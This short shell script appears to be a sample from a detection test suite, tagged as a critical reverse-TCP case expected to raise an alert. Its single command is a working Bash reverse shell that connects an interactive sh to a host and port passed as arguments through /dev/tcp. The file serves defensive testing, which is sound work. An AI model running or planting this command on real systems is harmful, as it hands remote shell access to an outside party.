#!/bin/sh
# @file bash-fd-5.sh
# @brief Sh started with the connection opened as descriptor 5 and copied over 0, 1 and 2.
# @author Santiago Caicedo
#
# source: revshells.com, Bash 5
# mode: reverse-tcp
# needs: bash
# expect: alert
# rule: R1
# severity: critical

exec bash -c "sh -i 5<> /dev/tcp/$1/$2 0<&5 1>&5 2>&5"
